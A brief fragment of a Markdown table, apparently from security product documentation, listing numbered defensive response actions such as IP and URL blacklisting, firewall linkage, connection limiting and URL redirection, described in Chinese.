| 4 | black_ip：IP 黑名单 |  |
| 5 | firewall：防火墙联动 |  |
| 6 | black_url：URL 黑名单 |  |
| 7 | ssn_limit：限制连接 |  |
| 8 | re_url：URL 重定向 |  |
